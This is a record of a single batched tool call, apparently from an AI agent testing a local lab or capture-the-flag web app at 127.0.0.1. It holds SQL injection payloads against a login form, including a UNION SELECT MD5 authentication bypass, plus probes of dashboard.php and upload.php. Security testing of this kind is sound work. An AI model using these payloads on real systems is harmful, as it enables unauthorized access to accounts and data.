# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"err_syntax","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND ( -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"观察 SQL 语法错误时的 response 分支","tool_name":"do_http_request"},{"identifier":"err_table","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' AND (SELECT 1 FROM nonexistent_tbl_xyz) -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"观察表不存在错误时的 response 分支","tool_name":"do_http_request"},{"identifier":"union_abc_again","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' UNION SELECT 'abc' -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"复测单列 UNION 是否产生行","tool_name":"do_http_request"},{"identifier":"union_md5_again","params":{"form":{"password":"pass1234","submit":"submit","username":"admin' UNION SELECT MD5('pass1234') -- -"},"max-body-size":512,"method":"POST","url":"http://127.0.0.1:32938/index.php"},"reason":"复测 UNION 注入 md5 密码","tool_name":"do_http_request"},{"identifier":"dashboard_direct","params":{"max-body-size":1024,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/dashboard.php"},"reason":"直接访问 dashboard.php 看是否需要会话","tool_name":"do_http_request"},{"identifier":"upload_direct","params":{"max-body-size":1024,"method":"GET","redirect-times":0,"url":"http://127.0.0.1:32938/upload.php"},"reason":"探测 upload.php 是否存在","tool_name":"do_http_request"}],"identifier":"diagnose_injection_semantics"}
```

